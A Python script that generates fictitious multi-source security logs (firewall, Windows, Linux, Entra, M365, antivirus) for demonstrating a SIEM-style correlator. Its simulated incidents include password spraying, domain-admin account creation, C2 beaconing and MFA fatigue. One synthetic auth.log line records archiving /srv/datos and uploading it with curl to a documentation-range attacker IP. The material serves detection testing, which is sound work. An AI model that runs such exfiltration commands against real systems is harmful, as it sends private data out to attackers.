"""Genera el escenario de demostración de SAURON.

Todo es FICTICIO: usuarios por rol (no personas), IPs de documentación
(RFC 5737: 192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24) y dominios
example. Sirve para mostrar y probar el correlador sin tocar datos reales.

Historia (10-12-2026):
  1) 02:58  spraying contra la VPN SSL desde 203.0.113.77 -> entra tecnico.faena
     03:10  barrido interno desde el túnel, fuerza bruta en el DC, reuso de svc_backup
     03:22  cuenta nueva soporte.temp a Domain Admins, servicio en SRV-ARCHIVOS
     03:30  beaconing a 198.51.100.23, DNS a dominio malicioso, 1,2 GB de salida
     03:58  borrado del registro de seguridad
  2) 09:40  fatiga MFA contra recepcion desde el extranjero -> regla de reenvío
  3) 06:10  escáner externo contra el firewall (ruido de internet)

Uso:  python generar_escenario.py      (escribe muestras/ y js/escenario-demo.js)
"""
import csv
import io
import json
import os
import random
from datetime import datetime, timedelta, timezone

AQUI = os.path.dirname(os.path.abspath(__file__))
RAIZ = os.path.dirname(AQUI)
MUESTRAS = os.path.join(RAIZ, "muestras")
random.seed(2026)

TZ = timezone(timedelta(hours=-3))  # Chile, horario de verano
DIA = datetime(2026, 12, 10, tzinfo=TZ)


def t(hhmmss, jitter=0):
    h, m, s = (int(x) for x in hhmmss.split(":"))
    d = DIA + timedelta(hours=h, minutes=m, seconds=s)
    if jitter:
        d += timedelta(seconds=random.uniform(0, jitter))
    return d


# --------------------------------------------------------------------- FortiGate
FG = []
_sess = [100000]


def fg(d, campos):
    _sess[0] += 1
    base = (
        f'date={d:%Y-%m-%d} time={d:%H:%M:%S} devname="FG-DEMO" devid="FGT60FTK00DEMO01" '
        f'eventtime={int(d.timestamp() * 1e9)} tz="-0300" '
    )
    partes = []
    for k, v in campos.items():
        if isinstance(v, (int, float)) or k.endswith("ip"):
            partes.append(f"{k}={v}")
        else:
            partes.append(f'{k}="{v}"')
    FG.append((d, base + " ".join(partes)))


def trafico(d, src, dst, dport, accion="accept", sent=None, rcvd=None, pais="Reserved",
            srcname=None, intf="internal", servicio=None):
    c = {
        "logid": "0000000013", "type": "traffic", "subtype": "forward",
        "level": "notice", "vd": "root", "srcip": src, "srcport": random.randint(40000, 65000),
        "srcintf": intf, "dstip": dst, "dstport": dport,
        "dstintf": "wan1" if not dst.startswith("10.") else "internal",
        "srccountry": "Reserved", "dstcountry": pais, "sessionid": _sess[0],
        "proto": 6, "action": accion, "policyid": 0 if accion == "deny" else 1,
        "service": servicio or {443: "HTTPS", 80: "HTTP", 445: "SMB", 3389: "RDP",
                                22: "SSH", 1433: "MS-SQL", 5985: "WINRM"}.get(dport, f"tcp/{dport}"),
        "sentbyte": sent if sent is not None else (0 if accion == "deny" else random.randint(800, 60000)),
        "rcvdbyte": rcvd if rcvd is not None else (0 if accion == "deny" else random.randint(2000, 900000)),
    }
    if srcname:
        c["srcname"] = srcname
    fg(d, c)


def dns(d, src, qname, accion="pass", cat=None):
    c = {"logid": "1501054802", "type": "utm", "subtype": "dns", "eventtype": "dns-response",
         "level": "information" if accion == "pass" else "warning", "vd": "root",
         "srcip": src, "dstip": "10.10.0.1", "qname": qname, "qtype": "A", "action": accion}
    if cat:
        c["catdesc"] = cat
        c["msg"] = "Domain was blocked because it is in the domain-filter list"
    fg(d, c)


INTERNOS = [f"10.10.0.{i}" for i in range(100, 140)]
DOMINIOS = ["outlook.office365.com", "login.microsoftonline.com", "www.google.com",
            "teams.microsoft.com", "www.sii.cl", "www.bancoestado.cl", "sharepoint.com",
            "update.microsoft.com", "www.youtube.com", "cdn.jsdelivr.net", "www.previred.com"]
EXTERNOS = ["13.107.42.14", "142.250.0.100", "52.96.0.20", "104.18.10.10", "20.190.0.5"]

# Ruido: navegación normal 07:30-12:00 y algo de madrugada (servidores)
for _ in range(1600):
    d = t("07:30:00") + timedelta(seconds=random.uniform(0, 4.5 * 3600))
    trafico(d, random.choice(INTERNOS), random.choice(EXTERNOS), random.choice([443, 443, 443, 80]),
            pais="United States")
for _ in range(500):
    d = t("07:30:00") + timedelta(seconds=random.uniform(0, 4.5 * 3600))
    dns(d, random.choice(INTERNOS), random.choice(DOMINIOS))
for _ in range(120):  # bloqueos sueltos normales
    d = t("07:30:00") + timedelta(seconds=random.uniform(0, 4.5 * 3600))
    trafico(d, random.choice(INTERNOS), random.choice(EXTERNOS), random.choice([25, 8080, 53]),
            accion="deny", pais="United States")
for _ in range(60):  # respaldo nocturno legítimo del servidor de archivos
    d = t("01:00:00") + timedelta(seconds=random.uniform(0, 3600))
    trafico(d, "10.10.0.50", "10.10.0.60", 445, srcname="SRV-ARCHIVOS", sent=random.randint(10**6, 5 * 10**6))

# Incidente 1 - spraying VPN
USUARIOS_SPRAY = ["bodega.norte", "contabilidad2", "recepcion.sur", "practicante", "tecnico.faena", "ventas.zona1"]
ATK = "203.0.113.77"
d = t("02:58:00")
for i in range(54):
    d += timedelta(seconds=random.uniform(4, 9))
    u = USUARIOS_SPRAY[i % len(USUARIOS_SPRAY)]
    fg(d, {"logid": "0101039426", "type": "event", "subtype": "vpn", "level": "alert", "vd": "root",
           "logdesc": "SSL VPN login fail", "action": "ssl-login-fail", "tunneltype": "ssl-web",
           "remip": ATK, "user": u, "group": "N/A", "reason": "sslvpn_login_permission_denied",
           "msg": "SSL user failed to logged in"})
d = t("03:07:12")
fg(d, {"logid": "0101039947", "type": "event", "subtype": "vpn", "level": "information", "vd": "root",
       "logdesc": "SSL VPN tunnel up", "action": "tunnel-up", "tunneltype": "ssl-tunnel",
       "remip": ATK, "tunnelip": "10.212.134.20", "user": "tecnico.faena", "group": "VPN-TERRENO",
       "msg": "SSL tunnel established"})
TUN = "10.212.134.20"
# barrido interno
d = t("03:10:00")
for host in range(2, 70):
    for port in (445, 3389, 22, 1433, 5985):
        d += timedelta(seconds=random.uniform(0.05, 0.4))
        dst = f"10.10.0.{host}"
        abierto = dst in ("10.10.0.10", "10.10.0.50", "10.10.0.51", "10.10.0.70") and port in (445, 3389, 22)
        trafico(d, TUN, dst, port, accion="accept" if abierto else "deny",
                sent=300 if abierto else 0, rcvd=200 if abierto else 0, intf="ssl.root")
# C2 beaconing + DNS + exfiltración desde SRV-ARCHIVOS
C2 = "198.51.100.23"
dns(t("03:29:40"), "10.10.0.50", "update-cdn-sync.net", accion="redirect", cat="Malicious Websites")
dns(t("03:29:41"), "10.10.0.50", "update-cdn-sync.net", accion="redirect", cat="Malicious Websites")
d = t("03:30:00")
while d < t("04:10:00"):
    trafico(d, "10.10.0.50", C2, 443, sent=random.randint(1800, 4200), rcvd=random.randint(500, 1500),
            pais="Netherlands", srcname="SRV-ARCHIVOS")
    d += timedelta(seconds=60 + random.uniform(-2, 2))
d = t("03:41:00")
for _ in range(6):
    trafico(d, "10.10.0.50", C2, 443, sent=random.randint(190, 215) * 10**6, rcvd=random.randint(10**5, 10**6),
            pais="Netherlands", srcname="SRV-ARCHIVOS")
    d += timedelta(seconds=random.uniform(50, 75))

# Incidente 3 - escáner externo contra la IP pública
SCAN = "198.51.100.200"
d = t("06:10:00")
for port in list(range(20, 1025, 7))[:120]:
    d += timedelta(seconds=random.uniform(0.2, 1.0))
    c = {"logid": "0000000013", "type": "traffic", "subtype": "local", "level": "notice", "vd": "root",
         "srcip": SCAN, "srcport": random.randint(40000, 65000), "srcintf": "wan1", "dstip": "192.0.2.10",
         "dstport": port, "dstintf": "root", "srccountry": "Germany", "dstcountry": "Chile",
         "sessionid": _sess[0], "proto": 6, "action": "deny", "policyid": 0, "service": f"tcp/{port}",
         "sentbyte": 0, "rcvdbyte": 0}
    fg(d, c)
for k in range(3):
    fg(t("06:12:00") + timedelta(seconds=k * 40), {
        "logid": "0419016384", "type": "utm", "subtype": "ips", "eventtype": "signature", "level": "alert",
        "vd": "root", "severity": "high", "srcip": SCAN, "srccountry": "Germany", "dstip": "192.0.2.10",
        "dstport": 443, "proto": 6, "action": "dropped",
        "attack": "Fortinet.SSL.VPN.Path.Traversal", "msg": "web_misc: Fortinet.SSL.VPN.Path.Traversal"})

FG.sort(key=lambda x: x[0])

# ------------------------------------------------------------- Windows (CSV)
WIN = []
CAB = ["TimeCreated", "Id", "MachineName", "TargetUserName", "TargetDomainName", "SubjectUserName",
       "IpAddress", "LogonType", "WorkstationName", "GroupName", "ServiceName", "TaskName", "Message"]


def win(d, eid, maquina, **kw):
    fila = {k: "" for k in CAB}
    fila.update({"TimeCreated": d.isoformat(timespec="milliseconds"), "Id": eid, "MachineName": maquina})
    fila.update(kw)
    WIN.append((d, fila))


MSG = {4624: "Se inició sesión correctamente en una cuenta.", 4625: "Error al iniciar sesión en una cuenta.",
       4720: "Se creó una cuenta de usuario.", 4728: "Se agregó un miembro a un grupo global con seguridad habilitada.",
       4732: "Se agregó un miembro a un grupo local con seguridad habilitada.",
       7045: "Se instaló un servicio en el sistema.", 1102: "Se borró el registro de auditoría.",
       4740: "Se bloqueó una cuenta de usuario."}
NOMBRES = ["bodega.norte", "contabilidad2", "recepcion.sur", "ventas.zona1", "rrhh.apoyo", "finanzas3",
           "operaciones1", "compras2", "jefatura.obras", "mesa.ayuda"]
for _ in range(400):
    d = t("07:45:00") + timedelta(seconds=random.uniform(0, 4 * 3600))
    u = random.choice(NOMBRES)
    win(d, 4624, "DC-DEMO01.demo.local", TargetUserName=u, TargetDomainName="DEMO",
        IpAddress=random.choice(INTERNOS), LogonType=3, WorkstationName=f"PC-{u.split('.')[0].upper()}",
        Message=MSG[4624])
for _ in range(25):
    d = t("08:00:00") + timedelta(seconds=random.uniform(0, 3.5 * 3600))
    u = random.choice(NOMBRES)
    win(d, 4625, "DC-DEMO01.demo.local", TargetUserName=u, TargetDomainName="DEMO",
        IpAddress=random.choice(INTERNOS), LogonType=3, Message=MSG[4625])
win(t("10:05:00"), 4740, "DC-DEMO01.demo.local", TargetUserName="finanzas3", SubjectUserName="DC-DEMO01$",
    Message=MSG[4740])
# Incidente 1 en el dominio
d = t("03:14:30")
for u in ["administrador", "admin.local", "admin.local", "admin.local", "svc_sql", "administrador", "admin.local", "svc_sql"]:
    d += timedelta(seconds=random.uniform(2, 6))
    win(d, 4625, "DC-DEMO01.demo.local", TargetUserName=u, TargetDomainName="DEMO", IpAddress=TUN,
        LogonType=3, WorkstationName="KALI", Message=MSG[4625])
win(t("03:16:05"), 4624, "DC-DEMO01.demo.local", TargetUserName="svc_backup", TargetDomainName="DEMO",
    IpAddress=TUN, LogonType=3, WorkstationName="KALI", Message=MSG[4624])
win(t("03:17:40"), 4624, "SRV-ARCHIVOS.demo.local", TargetUserName="svc_backup", TargetDomainName="DEMO",
    IpAddress=TUN, LogonType=10, WorkstationName="KALI", Message=MSG[4624])
win(t("03:18:55"), 4624, "SRV-APP.demo.local", TargetUserName="svc_backup", TargetDomainName="DEMO",
    IpAddress=TUN, LogonType=3, WorkstationName="KALI", Message=MSG[4624])
win(t("03:22:10"), 4720, "DC-DEMO01.demo.local", TargetUserName="soporte.temp", TargetDomainName="DEMO",
    SubjectUserName="svc_backup", Message=MSG[4720])
win(t("03:22:31"), 4728, "DC-DEMO01.demo.local", TargetUserName="soporte.temp", SubjectUserName="svc_backup",
    GroupName="Domain Admins", Message=MSG[4728])
win(t("03:22:50"), 4732, "SRV-ARCHIVOS.demo.local", TargetUserName="soporte.temp", SubjectUserName="svc_backup",
    GroupName="Administradores", Message=MSG[4732])
win(t("03:25:02"), 7045, "SRV-ARCHIVOS.demo.local", SubjectUserName="svc_backup", ServiceName="WinUpdSvc",
    Message="Se instaló un servicio en el sistema. Archivo: C:\\Windows\\Temp\\winupd.exe")
win(t("03:58:44"), 1102, "SRV-ARCHIVOS.demo.local", SubjectUserName="soporte.temp", Message=MSG[1102])
WIN.sort(key=lambda x: x[0])

# --------------------------------------------------------------- Linux auth.log
LX = []


def lx(d, proc, msg):
    LX.append((d, f"{d:%b} {d.day:>2} {d:%H:%M:%S} srv-reportes {proc}[{random.randint(900, 30000)}]: {msg}"))


for _ in range(30):
    d = t("08:00:00") + timedelta(seconds=random.uniform(0, 3 * 3600))
    lx(d, "sshd", f"Accepted publickey for operador from 10.10.0.{random.choice([101, 104])} port {random.randint(40000, 60000)} ssh2")
for _ in range(12):
    d = t("08:30:00") + timedelta(seconds=random.uniform(0, 3 * 3600))
    lx(d, "sudo", "operador : TTY=pts/0 ; PWD=/home/operador ; USER=root ; COMMAND=/usr/bin/systemctl status nginx")
lx(t("03:26:41"), "sshd", f"Accepted password for svc_backup from {TUN} port 50522 ssh2")
lx(t("03:27:30"), "sudo", "svc_backup : TTY=pts/1 ; PWD=/home/svc_backup ; USER=root ; COMMAND=/usr/bin/tar czf /tmp/.x.tgz /srv/datos")
lx(t("03:28:02"), "sudo", "svc_backup : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/curl -s -T /tmp/.x.tgz https://198.51.100.23/u")
LX.sort(key=lambda x: x[0])

# ------------------------------------------------------------ Entra sign-ins
EN = []
ENCAB = ["Date (UTC)", "Request ID", "User", "Username", "Application", "IP address", "Location", "Status",
         "Sign-in error code", "Failure reason", "Client app", "Multifactor authentication result"]


def en(d, upn, ip, loc, estado, codigo, motivo="", app="Office 365 Exchange Online", mfa=""):
    EN.append((d, {"Date (UTC)": d.astimezone(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
                   "Request ID": f"{random.getrandbits(64):016x}", "User": upn.split("@")[0],
                   "Username": upn, "Application": app, "IP address": ip, "Location": loc,
                   "Status": estado, "Sign-in error code": codigo, "Failure reason": motivo,
                   "Client app": "Browser", "Multifactor authentication result": mfa}))


for _ in range(220):
    d = t("07:40:00") + timedelta(seconds=random.uniform(0, 4.3 * 3600))
    u = random.choice(NOMBRES)
    en(d, f"{u}@demo.example", "192.0.2.10", "Santiago, Santiago Metropolitan, CL", "Success", 0,
       mfa="MFA requirement satisfied by claim in the token")
VIC = "recepcion@demo.example"
ATK2 = "192.0.2.150"
d = t("09:38:00")
en(d, VIC, ATK2, "Ashburn, Virginia, US", "Interrupted", 50074, "Strong Authentication is required.")
for _ in range(6):
    d += timedelta(seconds=random.uniform(25, 60))
    en(d, VIC, ATK2, "Ashburn, Virginia, US", "Failure", 500121,
       "Authentication failed during strong authentication request.", mfa="MFA denied; user declined the authentication")
d += timedelta(seconds=40)
en(d, VIC, ATK2, "Ashburn, Virginia, US", "Success", 0, mfa="MFA successfully completed")
EN.sort(key=lambda x: x[0])

# --------------------------------------------------------- M365 auditoría
M3 = []
for _ in range(40):
    d = t("08:00:00") + timedelta(seconds=random.uniform(0, 4 * 3600))
    u = random.choice(NOMBRES) + "@demo.example"
    M3.append((d, {"CreationDate": d.astimezone(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S"),
                   "UserIds": u, "Operations": "FileAccessed",
                   "AuditData": json.dumps({"CreationTime": d.astimezone(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S"),
                                            "Operation": "FileAccessed", "UserId": u, "ClientIP": "192.0.2.10",
                                            "Workload": "SharePoint", "ObjectId": "https://demo.sharepoint.com/doc.xlsx"})}))
d = t("09:47:30")
M3.append((d, {"CreationDate": d.astimezone(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S"),
               "UserIds": VIC, "Operations": "New-InboxRule",
               "AuditData": json.dumps({"CreationTime": d.astimezone(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S"),
                                        "Operation": "New-InboxRule", "UserId": VIC, "ClientIP": ATK2,
                                        "Workload": "Exchange",
                                        "Parameters": [{"Name": "Name", "Value": "."},
                                                       {"Name": "ForwardTo", "Value": "respaldo.recepcion@example.net"},
                                                       {"Name": "MarkAsRead", "Value": "True"},
                                                       {"Name": "DeleteMessage", "Value": "True"}]})}))
M3.sort(key=lambda x: x[0])

# ------------------------------------------------------ Bitdefender (CEF)
import hashlib as _h
HASH_WINUPD = _h.sha256(b"sauron-demo-winupd.exe").hexdigest()
BD = []
d = t("03:24:50")
BD.append(f"<134>{d:%b} {d.day:>2} {d:%H:%M:%S} gz-demo CEF:0|Bitdefender|GravityZone|7.9|35|FILE_INFECTED|9|"
          f"BitdefenderGZModule=av dvchost=SRV-ARCHIVOS dvc=10.10.0.50 "
          f"filePath=C:\\\\Windows\\\\Temp\\\\winupd.exe act=ignored suser=svc_backup "
          f"fileHash={HASH_WINUPD} rt={int(d.timestamp() * 1000)} BitdefenderGZMalwareName=Gen:Variant.Demo.Agent.1")
for k in range(3):
    d = t("10:20:00") + timedelta(minutes=k * 17)
    BD.append(f"<134>{d:%b} {d.day:>2} {d:%H:%M:%S} gz-demo CEF:0|Bitdefender|GravityZone|7.9|35|FILE_INFECTED|5|"
              f"BitdefenderGZModule=av dvchost=PC-VENTAS dvc=10.10.0.{120 + k} "
              f"filePath=C:\\\\Users\\\\ventas\\\\Downloads\\\\factura.zip act=deleted "
              f"rt={int(d.timestamp() * 1000)} BitdefenderGZMalwareName=Trojan.Demo.Zip")

IOC = """# Indicadores de compromiso (uno por línea; IP, dominio o hash)
# Ficticios para la demo
198.51.100.23
update-cdn-sync.net
"""


# ----------------------------------------------------------------- escritura
def csv_texto(cab, filas):
    buf = io.StringIO()
    w = csv.DictWriter(buf, fieldnames=cab, lineterminator="\n")
    w.writeheader()
    for _, f in filas:
        w.writerow(f)
    return buf.getvalue()


ARCHIVOS = {
    "fortigate-fg-demo.log": "\n".join(l for _, l in FG) + "\n",
    "dc-seguridad.csv": csv_texto(CAB, WIN),
    "srv-reportes-auth.log": "\n".join(l for _, l in LX) + "\n",
    "entra-inicios-sesion.csv": csv_texto(ENCAB, EN),
    "m365-auditoria.csv": csv_texto(["CreationDate", "UserIds", "Operations", "AuditData"], M3),
    "gravityzone-cef.log": "\n".join(BD) + "\n",
    "ioc-demo.txt": IOC,
}

os.makedirs(MUESTRAS, exist_ok=True)
for nombre, contenido in ARCHIVOS.items():
    with open(os.path.join(MUESTRAS, nombre), "w", encoding="utf-8", newline="\n") as fh:
        fh.write(contenido)

# Resultados SIMULADOS de VirusTotal para la demostración (las IPs de documentación no existen en VT).
def vt(tipo, valor, mal, sosp, total, **extra):
    gui = {"ip": "ip-address", "dominio": "domain", "hash": "file"}[tipo]
    r = {"tipo": tipo, "valor": valor, "encontrado": True, "malicioso": mal, "sospechoso": sosp,
         "inofensivo": max(0, total - mal - sosp - 20), "sin_deteccion": 20, "total": total,
         "reputacion": -mal * 4, "etiquetas": extra.pop("etiquetas", []), "motores": extra.pop("motores", []),
         "enlace": f"https://www.virustotal.com/gui/{gui}/{valor}"}
    r.update(extra)
    return r


MOT = ["Kaspersky: malware", "ESET: suspicious", "Fortinet: malware", "BitDefender: malicious", "Sophos: malware", "CrowdStrike: malicious"]
VT = {
    "ip:198.51.100.23": vt("ip", "198.51.100.23", 14, 2, 94, red="DEMO-HOSTING-AS", pais="NL", etiquetas=["c2"], motores=MOT),
    "dominio:update-cdn-sync.net": vt("dominio", "update-cdn-sync.net", 11, 3, 93, categorias=["malware", "command and control"], motores=MOT[:5]),
    "ip:203.0.113.77": vt("ip", "203.0.113.77", 6, 1, 94, red="DEMO-VPS-AS", pais="RO", etiquetas=["brute-force"], motores=MOT[:4]),
    "ip:192.0.2.150": vt("ip", "192.0.2.150", 3, 2, 94, red="DEMO-PROXY-AS", pais="US", etiquetas=["proxy"], motores=MOT[:3]),
    "ip:198.51.100.200": vt("ip", "198.51.100.200", 4, 0, 94, red="DEMO-SCAN-AS", pais="DE", etiquetas=["scanner"], motores=MOT[:4]),
    f"hash:{HASH_WINUPD}": vt("hash", HASH_WINUPD, 52, 1, 72, nombre="winupd.exe", tipo_archivo="Win32 EXE",
                              etiqueta_amenaza="trojan.demo/agent", motores=MOT),
    "dominio:example.net": vt("dominio", "example.net", 0, 0, 93, categorias=["dominio de ejemplo"]),
    "ip:13.107.42.14": vt("ip", "13.107.42.14", 0, 0, 94, red="MICROSOFT-CORP", pais="US"),
    "ip:142.250.0.100": vt("ip", "142.250.0.100", 0, 0, 94, red="GOOGLE", pais="US"),
    "ip:52.96.0.20": vt("ip", "52.96.0.20", 0, 0, 94, red="MICROSOFT-CORP", pais="US"),
}

demo = {"archivos": [{"nombre": n, "contenido": c} for n, c in ARCHIVOS.items() if not n.startswith("ioc")],
        "ioc": IOC, "vt": VT}
with open(os.path.join(RAIZ, "js", "escenario-demo.js"), "w", encoding="utf-8", newline="\n") as fh:
    fh.write("// Generado por herramientas/generar_escenario.py — datos ficticios\n")
    fh.write("window.SAURON_DEMO = " + json.dumps(demo, ensure_ascii=False) + ";\n")

for n, c in ARCHIVOS.items():
    print(f"{n:28} {c.count(chr(10)):6} líneas  {len(c.encode()) / 1024:8.1f} KB")
